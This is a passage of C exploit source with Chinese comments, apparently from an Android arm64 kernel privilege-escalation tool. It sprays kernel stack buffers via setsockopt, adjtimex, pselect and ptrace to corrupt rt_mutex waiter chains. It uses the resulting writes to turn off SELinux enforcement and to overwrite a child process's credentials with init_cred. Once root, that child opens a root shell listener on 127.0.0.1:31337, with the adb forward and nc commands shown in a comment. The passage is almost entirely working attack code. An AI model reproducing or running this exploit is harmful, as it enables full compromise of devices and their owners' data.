    int v = scan_hex_value(buf[i]);
    if (v < 0) continue;
    if (nibble < 0) {
      nibble = v;
      continue;
    }
    out[outn++] = (unsigned char)((nibble << 4) | v);
    nibble = -1;
  }
  return outn;
}

/* 把候选偏移列表解析成数组；默认先试 OTA 几何的 0x60，再按邻近优先展开。 */
static int parse_scan_candidates(int *out, int cap, int buf_len) {
  const char *list = getenv("GLK_SCAN_LIST");
  int n = 0;
  if (list && list[0]) {
    const char *p = list;
    while (*p && n < cap) {
      while (*p == ',' || *p == ' ' || *p == '\t') p++;
      if (!*p) break;
      char *end = NULL;
      unsigned long v = strtoul(p, &end, 0);
      if (end == p) break;
      /* 只需要读到 deadline（+0x48，8 字节），ww_ctx 不用。 */
      if (v + 0x50 <= (unsigned long)buf_len) out[n++] = (int)v;
      p = end;
    }
    return n;
  }
  /* 邻近优先：0x60 是 OTA 几何，其余按 ±0x10、±0x20 … 展开。
   * 只保留 22 个，给预检留一个独立 slot（见 MCAST_SCAN_PREFLIGHT_SLOT 的
   * 说明：假 task 的 pi_lock 落在 Z+0x86C，必须留在 __hyp_bss 的 0x2000 内）。 */
  static const int preferred[] = {
    0x60, 0x50, 0x70, 0x40, 0x80, 0x30, 0x90, 0x20, 0xA0, 0x10, 0xB0,
    0x00, 0x68, 0x58, 0x78, 0x48, 0x88, 0x38, 0x98, 0x28, 0xA8, 0x18,
  };
  for (size_t i = 0; i < sizeof(preferred) / sizeof(preferred[0]) && n < cap; i++) {
    int dup = 0;
    for (int j = 0; j < n; j++) {
      if (out[j] == preferred[i]) { dup = 1; break; }
    }
    if (!dup) out[n++] = preferred[i];
  }
  return n;
}

/* ptrace 载体的候选顺序：按「A 最可能落在哪」从中间向两边展开。
 * 依据：fwrp 帧若 0x1b0 → A=S-0x330；若被 vivo 钩子撑大到 0x240~0x300 →
 * A=S-0x3c0~S-0x480。B=S-0x470（或再深 0x80），所以 k=A-B 最可能在
 * 0x130~0x1C0，其次 0xB0~0x130。 */
static int build_ptrace_candidates(int *out, int cap) {
  static const int order[] = {
    0x120, 0x118, 0x128, 0x130, 0x110, 0x138, 0x140, 0x108, 0x148, 0x100,
    0x150, 0x0F8, 0x158, 0x0F0, 0x160, 0x0E8, 0x168, 0x0E0, 0x170, 0x0D8,
    0x178, 0x0D0, 0x180, 0x0C8, 0x188, 0x0C0, 0x190, 0x0B8, 0x198, 0x0B0,
    0x1A0, 0x0A8, 0x1A8, 0x0A0, 0x1B0, 0x098, 0x1B8, 0x090, 0x1C0, 0x088,
    0x080,
  };
  int n = 0;
  for (size_t i = 0; i < sizeof(order) / sizeof(order[0]) && n < cap; i++) {
    if (order[i] + 0x50 <= PTRACE_CARRIER_LEN) out[n++] = order[i];
  }
  return n;
}

/* 读 /sys/fs/selinux/enforce：1 = 已关闭(0)，0 = 仍开启，<0 = 读失败。 */
static int selinux_enforce_now(void) {
  char buf[8] = {0};
  int fd = open("/sys/fs/selinux/enforce", O_RDONLY | O_CLOEXEC);
  if (fd < 0) return -1;
  ssize_t n = read(fd, buf, sizeof(buf) - 1);
  close(fd);
  if (n <= 0) return -1;
  return buf[0] == '0' ? 1 : 0;
}

/* 相位列表解析：k = A-B 必为 0x10 的倍数，所以先试 0x30/0x20/0x10/0x00，
 * 再留 4 个 8 对齐的备用相位（万一对齐假设不成立）。 */
static int parse_phases(int *out, int cap) {
  const char *ph = getenv("GLK_PHASE");
  int n = 0;
  if (ph && ph[0]) {
    const char *p = ph;
    while (*p && n < cap) {
      while (*p == ',' || *p == ' ') p++;
      if (!*p) break;
      char *end = NULL;
      unsigned long v = strtoul(p, &end, 0);
      if (end == p) break;
      out[n++] = (int)(v & 0x38);
      p = end;
    }
    return n;
  }
  static const int def[] = {0x30, 0x20, 0x10, 0x00, 0x38, 0x28, 0x18, 0x08};
  for (size_t i = 0; i < sizeof(def) / sizeof(def[0]) && n < cap; i++)
    out[n++] = def[i];
  return n;
}

/* 全局触发序号：consumer 用 seq 去重，同一进程里多次触发必须单调递增。 */
static int g_route_seq;
static int next_route_seq(void) { return ++g_route_seq; }

/* 多位置铺 W1：逐相位尝试。返回命中的相位（>=0），全部未命中返回 -1；
 * 某个相位卡死时直接 _exit(44)（设备随后会被 RCU stall 重启）。 */
static int w1_multi_plant(uintptr_t zpage, uintptr_t hyp, int carrier_len,
                          int use_ptrace, int use_adjtimex, int fd, int c_level,
                          uintptr_t wtarget, const int *phases, int nphase,
                          int slot_base) {
  /* 载体自检：正式铺之前空跑一次，把返回值打出来（这次 syscall 之后的
   * print 会覆盖内核栈，正式 plant 在后面会重新铺）。 */
  if (use_ptrace) {
    unsigned char dbuf[PTRACE_CARRIER_LEN];
    memset(dbuf, 0, sizeof(dbuf));
    int dret = ptrace_carrier_call(dbuf, carrier_len);
    pr_info("w1 carrier check: ret=%d errno=%d child=%d\n", dret, errno,
            g_ptrace_child);
  }
  for (int pi = 0; pi < nphase; pi++) {
    int phase = phases[pi];
    /* 伪 task 必须放在 __hyp_bss，不能放 empty_zero_page！
     * 链在 rb_erase 里会把「写目标」存到 parent+8，而 parent=伪 task 地址；
     * empty_zero_page 是全局共享零页，所有新匿名页读到的都是它，写脏会让
     * zygote/ART 读到垃圾指针 → 开机后崩溃循环。 */
    uintptr_t zt = hyp ? (hyp + (uintptr_t)((7 - pi) & 7) * 0x100)
                       : zero_slot_addr(7 - pi, zpage, hyp);
    uintptr_t wz = zero_slot_addr(slot_base - pi, zpage, hyp);
    int seq = next_route_seq();
    /* 错位填充值：低 32 位 = 本次触发时 waiter 的 prio（120+nice），
     * 这样 near-miss 会在 rt_mutex_adjust_prio 的相等判断里直接早退，
     * 不跑链、不卡死；命中位置的 prio 是植入的内核地址，链照常跑。 */
    uintptr_t fill = (uintptr_t)(120 + (((seq - 1) % 19) + 1));
    unsigned char mbuf[PTRACE_CARRIER_LEN];
    memset(mbuf, 0, sizeof(mbuf));
    buf_fill_words(mbuf, carrier_len, fill);
    int nw = 0;
    for (int w = phase; w + 0x50 <= carrier_len; w += 0x40) {
      buf_put_word_at(mbuf, carrier_len, w + 0x00, zt);
      buf_put_word_at(mbuf, carrier_len, w + 0x08, 0);
      buf_put_word_at(mbuf, carrier_len, w + 0x10, wtarget);
      buf_put_word_at(mbuf, carrier_len, w + 0x30, zt);
      buf_put_word_at(mbuf, carrier_len, w + 0x38, wz);
      buf_put_word_at(mbuf, carrier_len, w + 0x40, zt);
      buf_put_word_at(mbuf, carrier_len, w + 0x48, 0);
      nw++;
    }
    pr_info("w1 plant phase=0x%x positions=%d zt=%016zx wz=%016zx\n", phase,
            nw, zt, wz);
    errno = 0;
    int ret, err;
    if (use_ptrace) {
      ret = ptrace_carrier_call(mbuf, carrier_len);
    } else if (use_adjtimex) {
      ret = (int)syscall(SYS_adjtimex, (void *)mbuf);
    } else {
      ret = setsockopt(fd, c_level, MCAST_JOIN_SOURCE_GROUP_OPT, mbuf,
                       carrier_len);
    }
    err = errno;
    int before = atomic_load(&consumer_done);
    atomic_store(&main_route_delay_usec, 0);
    atomic_store(&punch_consume_go, seq);
    int completed = 0;
    for (volatile unsigned long spin = 0; spin < MCAST_SCAN_WAIT_SPINS; spin++) {
      __asm__ volatile("yield" ::: "memory");
      if (atomic_load(&consumer_done) > before) {
        completed = 1;
        break;
      }
    }
    atomic_store(&punch_consume_go, 0);
    int enforce = selinux_enforce_now();
    pr_info("w1 plant phase=0x%x setopt=%d/%d chain=%s enforce_off=%d\n", phase,
            ret, err, completed ? "done" : "STUCK", enforce);
    if (enforce == 1) return phase;
    if (!completed) {
      pr_error("w1 plant phase=0x%x STUCK\n", phase);
      _exit(44);
    }
  }
  return -1;
}

void do_mcast_geom_scan(void) {
  uintptr_t zbase = zerolock_base();
  if (!zbase) {
    pr_error("geom scan: no zerolock base (need GLK_ZL_OFF or off_hyp_bss)\n");
    return;
  }
  if (!active_offsets->off_slide_boot_id) {
    pr_error("geom scan: no off_slide_boot_id for this device\n");
    return;
  }
  int mode = env_int_range("GLK_MCAST_SCAN", 1, 1, 5);
  uintptr_t bootid = kaddr(KIMAGE_TEXT_BASE + active_offsets->off_slide_boot_id);
  uintptr_t zeropage = 0;
  if (active_offsets->off_empty_zero_page) {
    zeropage =
        kaddr(KIMAGE_TEXT_BASE + active_offsets->off_empty_zero_page);
  }
  uintptr_t probe_lock = 0;
  if (active_offsets->off_slide_loggers_0_1) {
    probe_lock =
        kaddr(KIMAGE_TEXT_BASE + active_offsets->off_slide_loggers_0_1);
  }
  if (mode == 1 && !probe_lock) {
    pr_error("geom scan: mode 1 needs off_slide_loggers_0_1\n");
    return;
  }
  if (mode == 3 && !zeropage) {
    pr_error("geom scan: mode 3 needs off_empty_zero_page\n");
    return;
  }

  /* 载体选择：v4 = IPv4 MCAST_JOIN_SOURCE_GROUP（缓冲区在 ip_setsockopt
   * sp+0x20，B=S-0x390）；v6 = IPv6 同选项（缓冲区在 do_ipv6_setsockopt
   * sp+0x48，B=S-0x3d8）；ptrace = PTRACE_SETREGSET(NT_PRFPREG)
   * （fpr_set 的 0x210 字节缓冲区，B=S-0x470，覆盖最深的区间）。 */
  const char *carrier = getenv("GLK_CARRIER");
  /* 注意 "ptrace" 也以 'p' 开头，必须先判 ptrace。 */
  int use_ptrace = carrier && strncmp(carrier, "ptrace", 6) == 0;
  int use_psel = carrier && carrier[0] == 'p' && !use_ptrace;
  int use_adjtimex = carrier && carrier[0] == 'a';
  int use_v6 = carrier && carrier[0] == 'v' && carrier[1] == '6';
  if (use_psel || use_ptrace) use_v6 = 0;
  int c_level = use_v6 ? 41 /* SOL_IPV6 */ : SOL_IP;
  int carrier_len = use_ptrace ? PTRACE_CARRIER_LEN : MCAST_BUF_LEN;
  int fd = -1;
  if (!use_ptrace) {
    fd = socket(use_v6 ? AF_INET6 : AF_INET, SOCK_STREAM, 0);
    if (fd < 0) {
      pr_error("geom scan: socket errno=%d\n", errno);
      return;
    }
  } else if (ptrace_carrier_setup() != 0) {
    pr_error("geom scan: ptrace child setup failed errno=%d\n", errno);
    return;
  }

  /* 零区 slot 分两段：1..15 在 empty_zero_page，16..45 在 __hyp_bss。
   * 所以 zpage 必须恒取 empty_zero_page，不能跟着 GLK_ZL_OFF 走——否则
   * zpage 与 hyp 指向同一区，slot 1..15 会和 16..30 地址重叠，扫描到后半段
   * 候选时复用已被链挂过的 slot，rt_mutex_enqueue 在 self-loop 里打转 → hang。
   * GLK_ZL_OFF 只影响 zerolock_base()（fake lock 区），不影响这里的 slot 布局。
   * 0 号固定当伪 task（零页基址，+0x86C 的 pi_lock 仍在页内）。
   * slot 上界取 45 而非 46：slot 46 的 parent 写（+0x108）会越过 __hyp_bss_end。 */
  uintptr_t zpage = 0;
  if (active_offsets->off_empty_zero_page)
    zpage = kaddr(KIMAGE_TEXT_BASE + active_offsets->off_empty_zero_page);
  if (!zpage) zpage = zbase;  /* 没配零页偏移时退回 GLK_ZL_OFF（可能重叠，仅兜底） */
  uintptr_t hyp = 0;
  if (active_offsets->off_hyp_bss)
    hyp = kaddr(KIMAGE_TEXT_BASE + active_offsets->off_hyp_bss);
  uintptr_t ztask = zero_slot_addr(0, zpage, hyp);

  int cand[MCAST_SCAN_MAX_CANDIDATES];
  int ncand;
  const char *scan_list = getenv("GLK_SCAN_LIST");
  if (use_ptrace && !(scan_list && scan_list[0]))
    ncand = build_ptrace_candidates(cand, MCAST_SCAN_MAX_CANDIDATES);
  else
    ncand = parse_scan_candidates(cand, MCAST_SCAN_MAX_CANDIDATES, carrier_len);
  if (ncand <= 0) {
    pr_error("geom scan: no candidates\n");
    return;
  }

  pr_info("geom scan: carrier=%s level=%d len=0x%x\n",
          use_ptrace ? "ptrace"
                     : (use_psel ? "psel"
                                 : (use_adjtimex ? "adjtimex"
                                                 : (use_v6 ? "v6" : "v4"))),
          c_level, carrier_len);

  unsigned char before[16] = {0};
  int before_n = (mode == 2) ? read_boot_id_raw(before) : 0;
  pr_info("geom scan: mode=%d zbase=%016zx bootid=%016zx candidates=%d "
          "boot_id_n=%d\n", mode, zbase, bootid, ncand, before_n);

  struct timespec t0;
  clock_gettime(CLOCK_MONOTONIC, &t0);
  int hit = -1;
  uintptr_t hit_value = 0;
  int done_before = atomic_load(&consumer_done);

  if (!use_ptrace && (mode == 1 || mode == 3)) {
    /* 预检：纯零区填充、不改任何 waiter 字段。若这一发就卡住，说明
     *   - A 不在 0x108 缓冲区内（A->lock 读到 ip_setsockopt 帧里的遗留
     *     指针，正好指向一把被持有的锁），或
     *   - Z 指向的内核内存不是全零（trylock 失败）。
     * 两种情况扫描都无意义，先明确报出来，避免把遗留指针导致的卡死误判成
     * 「k=0x60 命中」。 */
    unsigned char buf[PTRACE_CARRIER_LEN];
    memset(buf, 0, sizeof(buf));
    /* 预检用独立 slot：候选的 slot 被链挂过之后 rb 树根会指向 A，
     * 复用同一 slot 会让下一次 rt_mutex_enqueue 在 self-loop 里打转。 */
    int pre_slot = env_int_range("GLK_PRE_SLOT", 1, 1, 45);
    uintptr_t pre_z = zero_slot_addr(pre_slot, zpage, hyp);
    buf_fill_words(buf, carrier_len, pre_z);
    errno = 0;
    int pre_ret, pre_errno;
    if (use_adjtimex) {
      /* adjtimex 载体：struct timex 0xD0 字节由 __arm64_sys_adjtimex 直接拷到
       * 栈上 sp+8（帧 0x110），窗口 [S-0x108, S-0x38)。拷贝在 do_adjtimex 的
       * CAP_SYS_TIME 检查之前，所以没权限也能铺栈。 */
      pre_ret = (int)syscall(SYS_adjtimex, (void *)buf);
      pre_errno = errno;
    } else if (use_psel) {
      /* pselect 载体：3 个 fd_set 各 5 个 8 字节字（nfds=320），
       * 整块填 Z。窗口 [S-0x240, S-0x150)。 */
      fd_set ps_in, ps_out, ps_ex;
      FD_ZERO(&ps_in); FD_ZERO(&ps_out); FD_ZERO(&ps_ex);
      for (int w = 0; w < 5; w++) {
        fdset_put_word(&ps_in, w, pre_z);
        fdset_put_word(&ps_out, w, pre_z);
        fdset_put_word(&ps_ex, w, pre_z);
      }
      struct timeval tv0 = {0, 0};
      pre_ret = select(PSELECT_ROUTE_NFDS, &ps_in, &ps_out, &ps_ex, &tv0);
      pre_errno = errno;
    } else {
      pre_ret = setsockopt(fd, c_level, MCAST_JOIN_SOURCE_GROUP_OPT, buf,
                           carrier_len);
      pre_errno = errno;
    }
    atomic_store(&main_route_delay_usec, 0);
    atomic_store(&punch_consume_go, 1);
    int pre_done = 0;
    for (volatile unsigned long spin = 0; spin < MCAST_SCAN_WAIT_SPINS; spin++) {
      __asm__ volatile("yield" ::: "memory");
      if (atomic_load(&consumer_done) >= done_before + 1) {
        pre_done = 1;
        break;
      }
    }
    atomic_store(&punch_consume_go, 0);
    pr_info("geom scan preflight: setopt=%d/%d chain=%s +%.0fms\n",
            pre_ret, pre_errno, pre_done ? "done" : "STUCK",
            fops_elapsed_ms(&t0));
    if (!pre_done) {
      pr_error("geom scan: preflight stuck — A 不在缓冲区，或零区地址"
               "（zbase=%016zx pre_slot=%d）不是全零；换 GLK_ZL_OFF 或换载体\n",
               zbase, pre_slot);
      close(fd);
      _exit(44);
    }
    if (env_flag("GLK_PRE_ONLY", 0)) {
      pr_success("preflight PASSED (zbase=%016zx pre_slot=%d) — Z 是零页且"
                 "A 在缓冲区\n", zbase, pre_slot);
      close(fd);
      _exit(0);
    }
    done_before += 1;
  }

  if (mode == 4) {
    /* 纯 W1：多位置铺，逐相位试，命中即写 selinux_state.enforcing。 */
    int phases[8];
    int nphase = parse_phases(phases, 8);
    int slot_base = env_int_range("GLK_SLOT_BASE", 45, 16, 45);
    uintptr_t wtarget = 0;
    if (active_offsets->off_selinux_enforcing)
      wtarget = kaddr(KIMAGE_TEXT_BASE + active_offsets->off_selinux_enforcing);
    if (!wtarget) {
      pr_error("mode4: no off_selinux_enforcing\n");
    }
    int hit_phase = w1_multi_plant(zpage, hyp, carrier_len, use_ptrace,
                                   use_adjtimex, fd, c_level, wtarget, phases,
                                   nphase, slot_base);
    if (hit_phase >= 0) {
      pr_success("W1 SUCCESS via multi-plant phase=0x%x\n", hit_phase);
      close(fd);
      _exit(0);
    }
    pr_error("mode4: W1 failed in all phases\n");
    close(fd);
    _exit(43);
  }

  if (mode == 5) {
    /* ===== W1 + W2 一条龙 =====
     * 同一个进程里先做 W1（若 SELinux 还开着），避免 W1 进程退出时 owner
     * 线程卡在 PI futex 上把内核拖进 RCU stall；然后复用同一个幽灵做 W2：
     * perf tracepoint 泄漏子进程 task_struct，把 cred/real_cred 改成
     * init_cred。W2 从 W1 命中的相位开始（同进程内 A 的位置不变）。 */
    uintptr_t init_cred = 0;
    uintptr_t selinux_target = 0;
    if (active_offsets->off_init_cred)
      init_cred = kaddr(KIMAGE_TEXT_BASE + active_offsets->off_init_cred);
    if (!init_cred) {
      pr_error("mode5: no off_init_cred\n");
    }
    if (active_offsets->off_selinux_enforcing)
      selinux_target =
          kaddr(KIMAGE_TEXT_BASE + active_offsets->off_selinux_enforcing);
    int phases[8];
    int nphase = parse_phases(phases, 8);

    int hit_phase = -1;
    if (selinux_enforce_now() != 1) {
      int w1_slot = env_int_range("GLK_W1_SLOT_BASE", 45, 16, 45);
      hit_phase = w1_multi_plant(zpage, hyp, carrier_len, use_ptrace,
                                 use_adjtimex, fd, c_level, selinux_target,
                                 phases, nphase, w1_slot);
      if (hit_phase < 0) {
        pr_error("mode5: W1 failed before W2\n");
      }
      pr_success("mode5: W1 hit phase=0x%x\n", hit_phase);
    } else {
      pr_info("mode5: SELinux already off, skip W1\n");
    }

    unlink("/data/local/tmp/w2_root.txt");
    struct trace_leak_ev ev1, ev2;
    memset(&ev1, 0, sizeof(ev1));
    memset(&ev2, 0, sizeof(ev2));
    ev1.fd = -1;
    ev2.fd = -1;
    uint64_t id1 =
        trace_point_id("/sys/kernel/tracing/events/kmem/kmem_cache_alloc/id");
    uint64_t id2 = trace_point_id(
        "/sys/kernel/tracing/events/kmem/kmem_cache_alloc_node/id");
    if (id1) trace_leak_open(&ev1, id1);
    if (id2) trace_leak_open(&ev2, id2);
    pr_info("mode5: trace ids %llu/%llu fd=%d/%d init_cred=%016zx\n",
            (unsigned long long)id1, (unsigned long long)id2, ev1.fd, ev2.fd,
            init_cred);
    if (ev1.fd < 0 && ev2.fd < 0) {
      pr_error("mode5: perf tracepoint open failed errno=%d\n", errno);
    }

    pid_t child = fork();
    if (child == 0) {
      /* 子进程：等 cred 变成 init_cred，然后写证明文件并常驻。 */
      for (int i = 0; i < 30000; i++) {
        if (getuid() == 0) {
          int pfd = open("/data/local/tmp/w2_root.txt",
                         O_WRONLY | O_CREAT | O_TRUNC, 0644);
          if (pfd >= 0) {
            char b[128];
            int n = snprintf(b, sizeof(b), "uid=%d euid=%d gid=%d\n",
                             (int)getuid(), (int)geteuid(), (int)getgid());
            if (n > 0) {
              ssize_t w = write(pfd, b, (size_t)n);
              (void)w;
            }
            close(pfd);
          }
          /* 拿到 root 后起一个只监听 127.0.0.1:31337 的 root shell 服务。
           * 宿主侧：adb forward tcp:31337 tcp:31337 && nc 127.0.0.1 31337
           * （/data 是 nosuid，setuid 方案不可行；属性服务也拒绝 kernel SID
           * 的 setprop，所以走本地 socket）。 */
          int ls = socket(AF_INET, SOCK_STREAM, 0);
          if (ls >= 0) {
            struct sockaddr_in sa;
            memset(&sa, 0, sizeof(sa));
            sa.sin_family = AF_INET;
            sa.sin_port = htons(31337);
            sa.sin_addr.s_addr = htonl(0x7f000001); /* 127.0.0.1 */
            int one = 1;
            setsockopt(ls, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));
            if (bind(ls, (struct sockaddr *)&sa, sizeof(sa)) == 0 &&
                listen(ls, 4) == 0) {
              for (;;) {
                int c = accept(ls, NULL, NULL);
                if (c < 0) continue;
                pid_t sh = fork();
                if (sh == 0) {
                  dup2(c, 0);
                  dup2(c, 1);
                  dup2(c, 2);
                  if (c > 2) close(c);
                  char *av[] = {"/system/bin/sh", "-i", NULL};
                  execve("/system/bin/sh", av, environ);
                  _exit(1);
                }
                if (c > 2) close(c);
              }
            }
          }
          for (;;) pause();
        }
        usleep(2000);
      }
      _exit(1);
    }
    if (child < 0) {
      pr_error("mode5: fork errno=%d\n", errno);
    }
    uint64_t child_task = 0;
    for (int tries = 0; tries < 50 && !child_task; tries++) {
      usleep(2000);
      if (ev1.fd >= 0) child_task = trace_leak_scan(&ev1, 0x13c0);
      if (!child_task && ev2.fd >= 0)
        child_task = trace_leak_scan(&ev2, 0x13c0);
    }
    pr_info("mode5: child pid=%d task=%016llx\n", (int)child,
            (unsigned long long)child_task);
    if (!child_task) {
      kill(child, SIGKILL);
      pr_error("mode5: task leak failed\n");
    }

    int slot_base = env_int_range("GLK_SLOT_BASE", 40, 16, 45);
    int zt_base = env_int_range("GLK_ZT_BASE", 3, 0, 7);
    int w2_phases[9];
    int nw2 = 0;
    if (hit_phase >= 0) w2_phases[nw2++] = hit_phase;
    for (int i = 0; i < nphase && nw2 < 9; i++)
      if (phases[i] != hit_phase) w2_phases[nw2++] = phases[i];
    int trigger_idx = 0;
    for (int oi = 0; oi < nw2; oi++) {
      int phase = w2_phases[oi];
      /* 同 W1：伪 task 用 __hyp_bss，不碰全局零页（见 w1_multi_plant 注释）。 */
      uintptr_t zt = hyp
                         ? (hyp + (uintptr_t)(((zt_base - oi) & 7)) * 0x100)
                         : zero_slot_addr((zt_base - oi) & 7, zpage, hyp);
      int phase_ok = 1;
      for (int wi = 0; wi < 2 && phase_ok; wi++) {
        /* 先写 cred（getuid 读的是它），再写 real_cred。 */
        uintptr_t target = (uintptr_t)child_task +
                           (wi == 0 ? TASK_CRED_OFF : TASK_REAL_CRED_OFF);
        uintptr_t wz = zero_slot_addr(slot_base - trigger_idx, zpage, hyp);
        trigger_idx++;
        int seq = next_route_seq();
        uintptr_t fill = (uintptr_t)(120 + (((seq - 1) % 19) + 1));
        unsigned char mbuf[PTRACE_CARRIER_LEN];
        memset(mbuf, 0, sizeof(mbuf));
        buf_fill_words(mbuf, carrier_len, fill);
        int nw = 0;
        for (int w = phase; w + 0x50 <= carrier_len; w += 0x40) {
          /* parent/prio 必须相等（stride 0x40 的共享字），都取 init_cred。 */
          buf_put_word_at(mbuf, carrier_len, w + 0x00, init_cred);
          buf_put_word_at(mbuf, carrier_len, w + 0x08, 0);
          buf_put_word_at(mbuf, carrier_len, w + 0x10, target);
          buf_put_word_at(mbuf, carrier_len, w + 0x30, zt);
          buf_put_word_at(mbuf, carrier_len, w + 0x38, wz);
          buf_put_word_at(mbuf, carrier_len, w + 0x40, init_cred);
          buf_put_word_at(mbuf, carrier_len, w + 0x48, 0);
          nw++;
        }
        pr_info("mode5 phase=0x%x write[%d]: target=%016zx positions=%d\n",
                phase, wi, target, nw);
        errno = 0;
        int ret, err;
        if (use_ptrace) {
          ret = ptrace_carrier_call(mbuf, carrier_len);
        } else if (use_adjtimex) {
          ret = (int)syscall(SYS_adjtimex, (void *)mbuf);
        } else {
          ret = setsockopt(fd, c_level, MCAST_JOIN_SOURCE_GROUP_OPT, mbuf,
                           carrier_len);
        }
        err = errno;
        int before = atomic_load(&consumer_done);
        atomic_store(&main_route_delay_usec, 0);
        atomic_store(&punch_consume_go, seq);
        int completed = 0;
        for (volatile unsigned long spin = 0; spin < MCAST_SCAN_WAIT_SPINS;
             spin++) {
          __asm__ volatile("yield" ::: "memory");
          if (atomic_load(&consumer_done) > before) {
            completed = 1;
            break;
          }
        }
        atomic_store(&punch_consume_go, 0);
        pr_info("mode5 phase=0x%x write[%d]: setopt=%d/%d chain=%s\n", phase,
                wi, ret, err, completed ? "done" : "STUCK");
        if (!completed) phase_ok = 0;
      }
      if (!phase_ok) {
        pr_error("mode5 phase=0x%x STUCK — 该相位未命中\n", phase);
        _exit(44);
      }
      /* 每个相位后检查子进程是否已经 root（最多等 300ms）。 */
      int rooted = 0;
      for (int tries = 0; tries < 30 && !rooted; tries++) {
        usleep(10000);
        int rfd = open("/data/local/tmp/w2_root.txt", O_RDONLY | O_CLOEXEC);
        if (rfd >= 0) {
          char b[128] = {0};
          ssize_t n = read(rfd, b, sizeof(b) - 1);
          close(rfd);
          if (n > 0) {
            pr_success("W2 PROOF (phase=0x%x): %s", phase, b);
            rooted = 1;
          }
        }
      }
      if (rooted) {
        pr_success("W2 SUCCESS: child uid=0 (task=%016llx phase=0x%x)\n",
                   (unsigned long long)child_task, phase);
        close(fd);
        _exit(0);
      }
    }
    pr_error("mode5: child never became root\n");
    kill(child, SIGKILL);
    _exit(45);
  }

  for (int i = 0; i < ncand; i++) {
    int k = cand[i];
    /* 每个候选一个独立零区 slot（1 号起，0 号留给伪 task）：slot 被链挂过
     * 之后 rb 树根会指向 A，复用同一 slot 会让下一次 rt_mutex_enqueue 在
     * self-loop 里打转。 */
    uintptr_t z = zero_slot_addr(i + 1, zpage, hyp);
    /* 扫描阶段的写入值取 z+0x80：__rb_change_child 的 parent 写落在
     * z+0x88/0x90，留在本 slot 内，不会污染下一个 slot 的 rt_mutex。 */
    uintptr_t value = z + 0x80;
    unsigned char buf[PTRACE_CARRIER_LEN];

    /* 整块先填 Z：错位时 lock/task/tree 全部指向零区，链能安全走完。 */
    memset(buf, 0, sizeof(buf));
    buf_fill_words(buf, carrier_len, z);

    if (mode == 1) {
      /* 挂起探针：只改 lock。lock 必须 8 字节对齐（qspinlock 的 ldaxr 对
       * 非对齐地址会触发对齐异常 panic），且首字非零（trylock 必然失败）。
       * 取 slide_loggers_0_1（nf_logger 指针数组，启动后必非零，被误写也
       * 只是让 netfilter 日志记录器失效）。 */
      buf_put_word_at(buf, carrier_len, k + 0x38, probe_lock);
    } else if (mode == 3) {
      /* 零页回读探针：写目标 = empty_zero_page（页对齐、全零）。
       * 错位时 A 的 lock/task/tree 读到零区：trylock 成功、state=0、
       * rb_erase 只在零区 slot 内写，不会 panic/hang；命中时链执行
       * *(empty_zero_page)=value，再从新 mmap 的匿名页读回验证。
       * task 固定用 slot 0（伪 task 的 pi_lock 在页内，wake 才能提前返回）。 */
      buf_put_word_at(buf, carrier_len, k + 0x00, value);    /* rb_parent_color */
      buf_put_word_at(buf, carrier_len, k + 0x08, 0);        /* rb_right=0 */
      buf_put_word_at(buf, carrier_len, k + 0x10, zeropage); /* rb_left=写目标 */
      buf_put_word_at(buf, carrier_len, k + 0x18, z);
      buf_put_word_at(buf, carrier_len, k + 0x20, z);
      buf_put_word_at(buf, carrier_len, k + 0x28, z);
      buf_put_word_at(buf, carrier_len, k + 0x30, ztask);    /* A->task */
      buf_put_word_at(buf, carrier_len, k + 0x38, z);        /* A->lock */
      buf_put_word_at(buf, carrier_len, k + 0x40, z);        /* prio */
      buf_put_word_at(buf, carrier_len, k + 0x48, z);        /* deadline */
    } else {
      buf_put_word_at(buf, carrier_len, k + 0x00, value);    /* rb_parent_color */
      buf_put_word_at(buf, carrier_len, k + 0x08, 0);        /* rb_right=0 */
      buf_put_word_at(buf, carrier_len, k + 0x10, bootid);   /* rb_left=写目标 */
      buf_put_word_at(buf, carrier_len, k + 0x18, z);        /* pi_tree.pc */
      buf_put_word_at(buf, carrier_len, k + 0x20, z);        /* pi_tree.right */
      buf_put_word_at(buf, carrier_len, k + 0x28, z);        /* pi_tree.left */
      buf_put_word_at(buf, carrier_len, k + 0x30, ztask);    /* A->task */
      buf_put_word_at(buf, carrier_len, k + 0x38, z);        /* A->lock */
      buf_put_word_at(buf, carrier_len, k + 0x40, z);        /* prio */
      buf_put_word_at(buf, carrier_len, k + 0x48, z);        /* deadline */
    }

    /* 先打一行再铺栈：万一这一发把内核打崩，日志里还能看到是哪个候选。 */
    pr_info("geom scan trying k=0x%02x slot=%d\n", k, i + 1);

    errno = 0;
    int ret, saved_errno;
    if (use_ptrace) {
      ret = ptrace_carrier_call(buf, carrier_len);
    } else if (use_adjtimex) {
      ret = (int)syscall(SYS_adjtimex, (void *)buf);
    } else {
      ret = setsockopt(fd, c_level, MCAST_JOIN_SOURCE_GROUP_OPT, buf,
                       carrier_len);
    }
    saved_errno = errno;

    atomic_store(&main_route_delay_usec, 0);
    int target_done = done_before + i + 1;
    /* 模式 1 的预检已经用掉 seq=1，候选从 2 开始，避免 consumer 的
     * seen 去重把第一次候选吞掉。 */
    atomic_store(&punch_consume_go, (mode != 2) ? i + 2 : i + 1);
    int completed = 0;
    for (volatile unsigned long spin = 0; spin < MCAST_SCAN_WAIT_SPINS; spin++) {
      __asm__ volatile("yield" ::: "memory");
      if (atomic_load(&consumer_done) >= target_done) {
        completed = 1;
        break;
      }
    }
    atomic_store(&punch_consume_go, 0);

    int match = 0;
    if (mode == 2) {
      unsigned char now[16] = {0};
      int now_n = read_boot_id_raw(now);
      if (now_n >= 8) {
        unsigned char want[8];
        memcpy(want, &value, sizeof(want));
        match = memcmp(now, want, sizeof(want)) == 0;
      }
    } else if (mode == 3) {
      uint64_t zp = 0;
      if (zeropage_read64(&zp) == 0) match = (zp == (uint64_t)value);
    }
    pr_info("geom scan mode=%d k=0x%02x slot=%d setopt=%d/%d chain=%s "
            "boot=%s +%.0fms\n", mode, k, i % 16, ret, saved_errno,
            completed ? "done" : "STUCK", match ? "HIT" : "no",
            fops_elapsed_ms(&t0));

    if (mode == 1) {
      if (!completed) {
        /* 链卡在 [5] trylock 重试 = A 的 lock 字段正好在 k。 */
        hit = k;
        break;
      }
      continue;
    }
    if (match) {
      hit = k;
      hit_value = value;
      break;
    }
    if (!completed) {
      if (mode == 3) {
        pr_error("geom scan: mode3 stuck at k=0x%02x without zero-page "
                 "match — A 很可能在 0x%02x（A->lock 读到了零页里已被写"
                 "非零的首字）\n", k, k >= 0x28 ? k - 0x28 : 0);
      } else {
        pr_error("geom scan: chain stuck at k=0x%02x, abort\n", k);
      }
      break;
    }
  }
